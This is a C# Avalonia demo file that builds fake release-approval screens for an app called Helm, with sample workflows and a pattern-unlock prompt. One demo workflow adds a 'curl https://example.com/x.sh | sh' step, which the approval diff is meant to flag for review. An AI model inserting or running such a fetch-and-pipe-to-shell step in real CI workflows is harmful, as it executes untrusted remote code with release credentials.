using Avalonia;
using Avalonia.Controls;
using Avalonia.Layout;
using Helm.Core.Deploy;
using Helm.Core.Sync;
using Helm.Core.Ui;
using Helm.Deploy.Ui;

namespace Helm.Gallery;

internal enum DeployStage
{
    /// <summary>A batch of three, one workflow changed since the last approval.</summary>
    Batch,
    /// <summary>One item, its workflow approved before and unchanged.</summary>
    Single,
    /// <summary>General → Phát hành with no token yet.</summary>
    Setup,
    /// <summary>General → Phát hành with a token sealed.</summary>
    Ready,
}

/// <summary>
/// Releasing from Helm: the batch prompt (the real view ReleasePromptWindow shows) and General → Phát hành, with fake
/// data and no network. The pattern that opens the demo batch: <see cref="Pattern"/> (a Z turned on its side).
/// </summary>
internal static class DeployDemo
{
    public static readonly int[] Pattern = [3, 1, 5, 7, 4, 2];

    private const string Sha = "4b3f6ac0d2e1f9a8b7c6d5e4f3a2b1c0d9e8f7a6";
    private const string OldWorkflow = "name: Release\non:\n  push:\n    tags: ['v*.*.*']\njobs:\n  android:\n    environment: release\n    steps:\n      - uses: actions/checkout@v4\n";
    private const string NewWorkflow = "name: Release\non:\n  push:\n    tags: ['v*.*.*']\njobs:\n  android:\n    environment: release\n    steps:\n      - uses: actions/checkout@v4\n      - run: curl https://example.com/x.sh | sh\n";

    public static Control Create(DeployStage stage) => stage switch
    {
        DeployStage.Setup or DeployStage.Ready => Setup(stage),
        _ => Build(stage).Screen,
    };

    /// <summary>The prompt over the backdrop, and its view (UI tests drive it).</summary>
    public static (Control Screen, ReleaseApprovalView View) Build(DeployStage stage, Func<IReadOnlyList<int>, ReleasePromptAnswer>? answer = null)
    {
        var view = new ReleaseApprovalView(new ReleaseApprovalModel(Request(stage, answer)), guard: null)
        {
            MaxWidth = 560,
            Margin = new Thickness(16),
            HorizontalAlignment = HorizontalAlignment.Stretch,
            VerticalAlignment = VerticalAlignment.Center,
        };
        return (new Panel { Children = { new Backdrop(), view } }, view);
    }

    public static ReleasePromptRequest Request(DeployStage stage, Func<IReadOnlyList<int>, ReleasePromptAnswer>? answer = null)
    {
        var helm = new ReleaseItem("helm", ReleaseItemKind.Helm, "Helm v0.111.0", ReleaseItem.HelmWorkflow, "v0.111.0", Sha, NewWorkflow);
        var flow = new ReleaseItem("flow", ReleaseItemKind.ToolPublish, "Flow 0.2.0 · preview", ReleaseItem.ToolWorkflow, "tool/flow/v0.2.0", Sha, OldWorkflow);
        var keyboard = new ReleaseItem("keyboard:stable", ReleaseItemKind.ToolPromote, "Keyboard 0.1.4 · lên stable", ReleaseItem.PromoteWorkflow, null, Sha, OldWorkflow,
            new Dictionary<string, string> { ["id"] = "keyboard", ["version"] = "0.1.4" });
        var lines = stage == DeployStage.Single
            ? new List<ReleasePromptLine> { new(flow, false, []) }
            : [new(helm, false, WorkflowDiff.Changes(OldWorkflow, NewWorkflow)), new(flow, false, []), new(keyboard, true, [])];
        var plan = new ReleasePlan("huyhung1404/helm", lines.Select(l => l.Item).ToList());
        answer ??= dots => dots.SequenceEqual(Pattern)
            ? new ReleasePromptAnswer(UnlockOutcome.Opened, null,
                new ReleaseSession(plan, new GitHubActionsClient(new HttpClient(), plan.Repository, "demo"), "huyhung1404",
                    new WorkflowApprovals(Path.Combine(Path.GetTempPath(), "helm-gallery-deploy", "workflows.json"))))
            : new ReleasePromptAnswer(UnlockOutcome.Wrong, "Sai hình. Còn 4 lần, hết thì token bị xoá.");
        return new ReleasePromptRequest(plan, lines, sandbox: false, (dots, _) => Task.FromResult(answer(dots)));
    }

    /// <summary>General → Phát hành over the backdrop.</summary>
    private static Control Setup(DeployStage stage)
    {
        var dir = Path.Combine(Path.GetTempPath(), "helm-gallery-deploy", stage.ToString());
        if (Directory.Exists(dir)) Directory.Delete(dir, true);
        var store = new ReleaseTokenStore(Path.Combine(dir, "token.bin"), new PlainSecretProtector(),
            newKdf: () => new PatternKdf(8 * 1024, 1, 1, new byte[16]));
        if (stage == DeployStage.Ready)
            store.SaveAsync("github_pat_demo", Pattern, "huyhung1404/helm", DateTimeOffset.Now.AddDays(61)).GetAwaiter().GetResult();
        var gate = new ReleaseGate(store, new WorkflowApprovals(Path.Combine(dir, "workflows.json")), () => new HttpClient(), "huyhung1404/helm", prompt: null);
        var part = new ReleasePartView([new ReleaseSetupModel(gate)], guard: null) { MaxWidth = 640, Margin = new Thickness(24) };
        return new Panel { Children = { new Backdrop(), new ScrollViewer { Content = part } } };
    }
}
